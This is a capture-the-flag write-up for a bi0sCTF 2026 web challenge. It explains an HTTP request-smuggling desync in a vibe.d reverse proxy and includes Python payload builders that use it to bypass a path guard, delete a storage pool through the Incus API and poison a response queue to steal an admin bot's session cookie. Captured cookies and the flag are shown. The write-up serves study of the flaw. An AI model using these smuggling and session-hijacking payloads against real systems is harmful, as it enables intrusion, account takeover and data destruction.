# ironvault

**Event:** bi0sCTF 2026
**Category:** Web
**Flag:** `bi0sctf{ironman_returns_in_dday}`

---

**Stack:** a vibe.d (D) reverse proxy in front of three containers: a Node/Express console
(`app`), an Incus storage daemon reached over `bridge.py` on `incusd:18443`, and a Puppeteer
"admin bot". 31 teams solved it.

## Summary

The whole challenge is one framing disagreement between two HTTP parsers. The vibe.d proxy is
the only thing standing between the internet and the Incus API: it forbids any path that
starts with `/1.0` and rewrites `/vault/…` requests before handing them to incusd. It never
looks inside the request *body*. If I send a chunked request whose `Transfer-Encoding` value
is spelled `CHUNKED` instead of `chunked`, the vibe.d server still decodes the body, but the
proxy then forwards that body verbatim, still labelled chunked, without re-encoding it. incusd
re-parses it as chunked, the leading zero chunk ends the outer request early, and everything
after it is read as a second request on the same pooled connection. That second request arrives
at incusd as the trusted root client, with the `/1.0` guard bypassed. I used the primitive
twice: first to *write* to incusd and destroy the app's seal file, then against the proxy-to-app
connection to poison a response queue and steal the admin bot's session.

## Solution / Exploit

### Step 1 - the desync

The guard is a path check on the outer request, in `work/src/proxy/source/app.d`:

```d
if (path.startsWith("/1.0") || path.startsWith("//1.0")) {
    res.statusCode = HTTPStatus.forbidden;
    res.writeBody("forbidden", "text/plain");
    return;
}
...
if (path.startsWith("/vault/")) {
    if (req.method == HTTPMethod.GET || req.method == HTTPMethod.HEAD)
        req.requestURI = path["/vault".length .. $];
    toIncus(req, res);
    return;
}
```

The reason it is bypassable is in how vibe.d's HTTP client re-encodes a body it has just
decoded. It recognises the transfer coding only when the header value is the exact lowercase
string `chunked`; on any other spelling it does not re-chunk, it passes the decoded bytes
through as-is while the header still says chunked. The HTTP *server* side accepts any casing,
so the incoming `Transfer-Encoding: CHUNKED` is decoded on entry and then forwarded raw.
incusd, case-insensitive again, parses that raw body as chunked.

So the smuggled request is stuffed after a zero chunk inside the body:

```python
def _smuggled(method, path, body):
    req = method + b" " + path + b" HTTP/1.1\r\nHost: incusd:18443\r\n"
    if body:
        req += b"Content-Type: application/json\r\nContent-Length: %d\r\n" % len(body)
    return req + b"Connection: keep-alive\r\n\r\n" + body

decoded = b"0\r\n\r\n" + self._smuggled(method, path, body)
payload = (b"GET /vault/1.0/instances HTTP/1.1\r\nHost: " + self._hdr +
           b"\r\nTransfer-Encoding: CHUNKED\r\n\r\n" + chunk(decoded))
```

The outer request is a legitimate `GET /vault/1.0/instances`, which the proxy rewrites and
forwards. The decoded body is `0\r\n\r\n` followed by the real request written with its full
`/1.0/...` path, so nothing needs rewriting. incusd sees the zero chunk, closes request one,
and treats the tail as a fresh pipelined request from the trusted client.

### Step 2 - unseal the vault

The app decides whether the flag is readable from the mere existence of a file
(`work/src/app/server.js`):

```js
function isSealed() {
  const pool = fs.readFileSync(POOL_NAME_FILE, "utf8").trim();   // /var/lib/incus/pool-name
  const root = `${POOLS_DIR}/${pool}`;                            // /var/lib/incus/storage-pools/<pool>
  if (!fs.existsSync(root)) return true;
  return fs.existsSync(`${root}/custom-snapshots/.lock`);
}
```

The app container mounts the same `incus-data` volume as incusd, read-only. Read-only is
enough: I do not need to write the `.lock` file, I only need incusd to delete the directory
that contains it. Deleting the storage pool does exactly that, because the dir driver's pool
delete `RemoveAll()`s the pool path. The incusd entrypoint creates the pool and the seal:

```sh
mkdir -p "/var/lib/incus/storage-pools/$POOL/custom-snapshots"
touch "/var/lib/incus/storage-pools/$POOL/custom-snapshots/.lock"
printf '%s' "$POOL" > /var/lib/incus/pool-name
```

Incus will not delete a pool that is still `used_by` anything, so the unseal is: delete every
instance, delete every custom volume, clear the default profile's root disk device, then delete
and recreate the pool.

```
[*] storage pool: pool-3f4b4ab126d1
    - default profile devices cleared -> {"type":"sync","status":"Success",...}
    - delete pool   -> {"type":"sync","status":"Success",...}
    - recreate pool -> {"type":"sync","status":"Success","metadata":null}
[*] <pool>/custom-snapshots/.lock removed -> vault unsealed
```

I confirmed it non-destructively through a second app route. `/admin/flag?prefix=` sets an
`ETag` only when `!isSealed() && flagText() >= prefix`, so the presence of the ETag is a
read-only seal oracle:

```js
if (!isSealed() && flagText() >= prefix) {
    res.set("ETag", tag);
}
```

### Step 3 - steal the admin bot's session

`/flag` needs the admin session, and the admin password is a random secret written to
`/run/ironvault/bot-pass`, shared only with the bot container. So I let the bot log itself in
and take the cookie.

The same desync, aimed at the proxy-to-app connection instead of the proxy-to-incus one, leaves
one orphaned response buffered on the pooled upstream socket. From then on the response queue
is one deep, so every request I make is answered with the *previous* request's response. The
bot logs in with `POST /login` and gets `302 -> /admin/flag` plus `Set-Cookie: connect.sid=…`.
If my poison payload's smuggled request is `GET /login`, then once the bot's login POST goes
through, its `302 + Set-Cookie` response comes back to one of my polls.

```python
def poison(self):
    smuggled = (b"GET /login HTTP/1.1\r\nHost: vault.test\r\n"
                b"Connection: keep-alive\r\n\r\n")
    payload = (b"GET /healthz HTTP/1.1\r\nHost: " + self._hdr +
               b"\r\nTransfer-Encoding: CHUNKED\r\n\r\n" + chunk(b"0\r\n\r\n" + smuggled))
```

The live harvest, cookie intact:

```
*** COOKIE: connect.sid=s%3AgWJMKgs02pV43tvOZPnjexT6fP6t4aFf.kv%2BToaVChpOMJFmw5XK8kVdtpRfL95bPsm0N8ky5HUo
*** RAW: HTTP/1.1 302 Found ... Location: /admin/flag ...
         Set-Cookie: connect.sid=s%3AgWJMKgs02pV43tvOZPnjexT6fP6t4aFf...; Domain=vault.test; Path=/; HttpOnly; SameSite=Lax
```

Every poll is itself a `GET /login`. That detail matters and I explain why under the dead ends
below: it keeps handing the bot a login form whether the browser launch is fast or slow.

### Step 4 - read the flag

`GET /flag` with the stolen cookie returns `process.env.FLAG` once unsealed:

```
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 33

bi0sctf{ironman_returns_in_dday}}
```

## Flag(s)

```
bi0sctf{ironman_returns_in_dday}
```

The server body is actually `bi0sctf{ironman_returns_in_dday}}` - 33 bytes ending in two
closing braces. The registered flag is the single-brace form. The exploit's regex
`bi0sctf\{[^}\s]*\}` stops at the first `}` and yields the accepted string. Worth checking the
raw bytes before submitting; a naive copy off the screen grabs the stray brace.

## Notes / Pitfalls

**The unseal almost went down four wrong paths.** Each one "should" have worked and did not:

- Bind-mounting the seal directory into a running instance. Incus happily accepts a disk device
  with an absolute `source`, so `POST /1.0/instances/<n>` with a device pointing at
  `<pool>/custom-snapshots` returns Success. But the deployment runs incusd unprivileged (no
  `privileged: true` or `cap-add` in `docker-compose.yml`), so instance start answers
  `501 not implemented` and the container never comes up, which means `/mnt/snap/.lock` is
  unreachable through the instance file API.
- Adopting `custom-snapshots` itself as a pool `source`, so a pool delete removes just that
  directory. The pool-source guard is bypassable (`/proc/self/root/var/lib/incus/...` is not a
  literal prefix match, so the "is within the Incus directory" check does not fire), but
  adoption also requires the source to be an existing *empty* directory, and `custom-snapshots`
  always contains `.lock`, so it fails with "isn't empty". A file source fails differently
  (`readdirent ... not a directory`), and `PUT /1.0/storage-pools/<p>` refuses to change the
  source unless the pool is pending.
- Putting `source` in a custom volume config. The dir driver rejects the key outright.
- Symlink or `..` escapes from the instance/volume file APIs. Those are chrooted through
  securejoin, so they never reach `/var/lib/incus`.

**Two timing traps made the session theft fail the first time.** Polling too early steals the
bot's own login page: the bot reaches `GET /login` roughly 150-300 ms after `/report`, and any
request of mine in that window eats the orphaned login page, so the bot finds no
`input[name="username"]` and never logs in at all. Poisoning twice in a row eats the cookie,
because the second poison consumes the queued `302 + Set-Cookie` response and throws it away.
Making every poll a `GET /login` fixes both: the bot's own login request always finds a form,
the pooled connection stays warm past the app's ~5 s idle drop, and the one `302 + Set-Cookie`
response can only land on a poll that scans for it.

**The visitor URL handed to the bot has to be dead.** I pointed it at `http://127.0.0.1:81/`.
Anything that page fetched from the app, even a favicon, would consume the queued login response
before I could read it. The bot also has a single global `busy` lock with `BOT_TIMEOUT` at 900 s,
so there is effectively one visit per 15 minutes and the harvest has to complete on the first
one.

**The `/report` route answers with the proxy's own chunked framing.** The `/report -> 202
Accepted` reply came back headed `Transfer-Encoding: …`, which is just the proxy's transport;
it is not something the app said.

## Artifacts in this folder

| Path | What |
|---|---|
| `work/exploit.py` | One-shot exploit: unseal, session theft, flag read (stdlib only) |
| `work/hunt.py` | Logged live harvest of the bot session |
| `work/oracle.py` | Independent confirmation of the flag via the `/admin/flag` ETag oracle |
| `work/src/proxy/source/app.d` | Shipped vibe.d proxy source (the desync lives here) |
| `work/src/app/server.js` | Console: seal logic, `/login`, `/flag`, `/admin/flag` |
| `work/src/incus/bridge.py`, `work/src/incus/entrypoint.sh` | TCP-to-unix bridge and the pool/seal setup |
| `work/src/bot/bot.js` | Puppeteer bot: fresh browser, `POST /login`, then visits the reported URL |
| `work/flag_live_raw_http.bin` | Raw `200` response bytes carrying the flag |
| `work/local/` | Local test scripts: framing probes, fake-incus capture, per-step checks |
| `challenge.json`, `chall-info.txt` | Platform metadata |

The `work/src/.env` placeholder `bi0sctf{fake_flag_for_testing}` is a local value, not a
submission flag; the real flag only exists in a running instance's environment.
